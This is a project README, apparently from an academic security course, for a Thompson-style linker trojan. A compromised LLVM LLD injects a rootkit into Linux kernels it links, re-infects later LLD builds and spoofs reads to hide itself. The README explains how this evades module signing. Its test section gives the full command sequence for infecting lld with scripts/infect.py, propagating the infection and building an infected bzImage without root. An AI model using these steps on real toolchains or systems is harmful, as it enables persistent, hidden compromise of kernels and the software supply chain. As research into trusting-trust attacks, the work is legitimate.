# Thompson Rootkit
## Description
For this project we will implement a sort of [Thompson Hack](https://www.cs.cmu.edu/~rdriley/487/papers/Thompson_1984_ReflectionsonTrustingTrust.pdf) into LLVM LLD in order to infect the kernel with our rootkit during build time. Once an infected LLD detects that it links the linux kernel, it will inject our rootkit into the newly-built kernel. In order for the infection to persist, an infected LLD will also re-infect itself, if it detects that it is linking a new version of LLD.

### Why is this interesting?
One of the weakpoints of the current rootkit is that loading the LKM is trivially preventable by:
 1. Require LKMs to be signed
 2. Not giving root to random programs
 3. Preventing loading of (non-allowlisted) LKMs
 4. ...

Infecting the compiler toolchain (in this case: the linker) that builds the kernel completely circumvents issue 1 and 3 by infecting the kernel itself before signing happens. Issue 2 is only a minor concern, because while the initial infection of the system linker will likely still require root, the re-infecting nature of the Thompson Hack means that infecting a local toolchain could be enough to eventually also infect the system toolchain of any users that use the initially-infected linker to bootstrap their system toolchain.
To the best of our knowledge a Thompson Hack targeting the kernel hasn't been done yet, so this idea would be novel.

### Features:
- Initial infection by inserting a malicious object file into the already-built LLD
- [Modifying the rootkit LKM to work when compiled into the kernel]
- Kernel infection + re-infection behaviour
- Re-infection of lld/kernel from the kernel
- Spoofing reads such that reading an infected lld/kernel will return a clean version

## How to test
Set up ```llvm``` version 22.1.8 (Other versions will probably work fine, but aren't tested yet).
The ```-B.``` CXX flag is needed so that ```clang``` will prefer a ```ld.lld``` inside ```$LLVM_PATH/build``` over the system ```lld```
```sh
export LLVM_PATH=</path/to/llvm>
git clone https://github.com/llvm/llvm-project --branch=llvmorg-22.1.8 --depth 1 $LLVM_PATH
cd $LLVM_PATH
cmake -GNinja\
 -S llvm build\
 -DCMAKE_CXX_FLAGS="-B."\
 -DLLVM_USE_LINKER=lld\ 
 -DCMAKE_BUILD_TYPE=Release\
 -DLLVM_TARGETS_TO_BUILD=''\
 -DLLVM_ENABLE_PROJECTS='lld'\
 -DLLVM_ENABLE_RUNTIMES=''\
 -DBUILD_SHARED_LIBS=false\
 -DCMAKE_DISABLE_PRECOMPILE_HEADERS=off
ninja -C build
```

Setup the debian ```linux``` 6.12.74 source code, generate ```defconfig```, enable ```FUNCTION_TRACER```, then compile. ```KERNEL_SRC``` needs to be defined for the following steps to work:
```sh
export KERNEL_SRC=<path/to/linux/src>
cd $KERNEL_SRC
make defconfig
make menuconfig # Enable FUNCTION_TRACER
make -j$(nproc)
```

Compile and setup the quine:
```sh
cd <path/to/project>
scripts/bootstrap.sh gen
```

Initially infect lld and place it in ```$LLVM_PATH/build``` so that it is used when linking the next ```lld```.
Note that the initially-infected binary should be saved, so we can test the rootkit's read spoofing on it later.
```sh
scripts/infect.py $LLVM_PATH/build/bin/lld gen/quine $LLVM_PATH/build/ld.lld
cp $LLVM_PATH/build/ld.lld lld.inf
```

Use the infected ```lld``` to build a new infected ```lld```. Repeat as many times as wanted (At least two times, since the first time will use a different code-path from all subsequent runs).
```sh
# Trigger re-link of lld
rm $LLVM_PATH/build/bin/lld; ninja -C $LLVM_PATH/build
# Prepare next round, so that it uses the newly-built lld
cp $LLVM_PATH/build/bin/lld $LLVM_PATH/build/ld.lld
```

Now check that the final ```lld``` is still infected:
<!---TODO: This check assumes that the libc::println's are compiled in. Find a more consistent sanity-check--->
```sh
$LLVM_PATH/build/bin/lld -o lld 2>&1 | grep "\[RK\]"
```
If the grep command finds a match, then ```lld``` is properly infected, and should be ready to use to infect the kernel:
```sh
cd $KERNEL_SRC
# Trigger re-link of vmlinux.o
rm vmlinux.o
make LD=$LLVM_PATH/build/bin/ld.lld -j$(nproc)
```

Congratulations, you have an infected ```bzImage``` without needing ```root``` permissions. Test it by appending the following to the qemu cmdline of the debian VM:
```sh
-kernel $KERNEL_SRC/arch/x86/boot/bzImage\
-initrd </path/to/guest/initrd.img>\
-append 'console=ttyS0 root=/dev/vda1'\
```

To test whether the rootkit is successfully loaded and the read spoofing works properly, reading the saved initially-infected lld should return a clean lld (i.e.: the following shouldn't return a result), while on the host this should return the infected lld (i.e.: the following should return a result):
```sh
readelf -lW <path/to/initially/infected/lld.inf> | grep "RWE"
```
